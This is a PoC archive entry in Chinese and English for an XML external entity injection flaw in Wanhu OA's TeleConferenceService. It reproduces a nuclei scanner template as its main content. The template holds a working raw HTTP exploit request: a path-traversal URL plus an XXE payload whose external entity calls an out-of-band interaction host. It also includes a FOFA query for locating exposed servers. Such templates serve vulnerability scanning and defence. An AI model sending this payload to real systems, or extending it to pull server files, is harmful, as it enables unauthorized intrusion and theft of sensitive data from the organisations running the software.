---
title: 'wanhu-teleconferenceservice-xxe: Wanhu OA TeleConferenceService Interface - XML External Entity Injection'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: Wanhu OA TeleConferenceService
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhu-teleconferenceservice-xxe.yaml
biupoc_url: https://poc.biu.life/ti/8ugCVzmBW4WyZfBNs698QDNLeZ2KQr2VjHrxn61yZ13x7Nj5qlPDMRLZBX_hw109MkHL_atWCI0EiPw-k5I_baEbw8zIhx-73b70iCFav_m6kRGrd-ANaA8be2X4AgqR0dFBgLuiIg7Pjijiu4U3
references:
- https://pentest-tools.com/vulnerabilities-exploits/wanhu-oa-teleconferenceservice-interface-xml-external-entity-injection_25532
- http://wiki.peiqi.tech/wiki/oa/万户OA/万户OA%20TeleConferenceService%20XXE注入漏洞.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20TeleConferenceService%20XXE%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/SleepingBag945/dddd/releases
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# wanhu-teleconferenceservice-xxe: Wanhu OA TeleConferenceService Interface - XML External Entity Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8ugCVzmBW4WyZfBNs698QDNLeZ2KQr2VjHrxn61yZ13x7Nj5qlPDMRLZBX_hw109MkHL_atWCI0EiPw-k5I_baEbw8zIhx-73b70iCFav_m6kRGrd-ANaA8be2X4AgqR0dFBgLuiIg7Pjijiu4U3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wanhu OA TeleConferenceService
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an XXE injection vulnerability in the Wanhu OA TeleConferenceService interface. An attacker can use the vulnerability to continue XXE injection to obtain sensitive information on the server.

## PoC

```yaml
id: wanhu-teleconferenceservice-xxe

info:
  name: Wanhu OA TeleConferenceService Interface - XML External Entity Injection
  author: SleepingBag945
  severity: high
  description: |
    There is an XXE injection vulnerability in the Wanhu OA TeleConferenceService interface. An attacker can use the vulnerability to continue XXE injection to obtain sensitive information on the server.
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20TeleConferenceService%20XXE%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
    - https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20TeleConferenceService%20XXE%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-611
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="万户网络-ezOFFICE"
  tags: wanhu,oa,xxe,vuln

http:
  - raw:
      - |
        POST /defaultroot/iWebOfficeSign/OfficeServer.jsp/../../TeleConferenceService HTTP/1.1
        Host: {{Hostname}}

        <?xml version="1.0" encoding="UTF-8" ?>
        <!DOCTYPE ANY [
        <!ENTITY xxe SYSTEM "http://{{interactsh-url}}" >]>
        <value>&xxe;</value>

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: word
        part: body
        words:
          - "<response>"
          - "<retcode>"
        condition: and

      - type: word
        part: header
        words:
          - "text/xml"
# digest: 490a004630440220116f4bd5af5b094605c4ad0da520d8eda62c7d7fdc85ffb06fa098a729c4889002207a702f823559c2c1a5e86a23aa5e8434e3b9375b098976fe4de940ea87bb3376:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wanhu-teleconferenceservice-xxe-wanhu-oa-teleconferenceservice-interface-xml-external-enti.yaml`](../../pocs/2025/2025_wanhu-teleconferenceservice-xxe-wanhu-oa-teleconferenceservice-interface-xml-external-enti.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhu-teleconferenceservice-xxe.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wanhu-oa-teleconferenceservice-interface-xml-external-entity-injection_25532
- http://wiki.peiqi.tech/wiki/oa/万户OA/万户OA%20TeleConferenceService%20XXE注入漏洞.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20TeleConferenceService%20XXE%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/SleepingBag945/dddd/releases
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
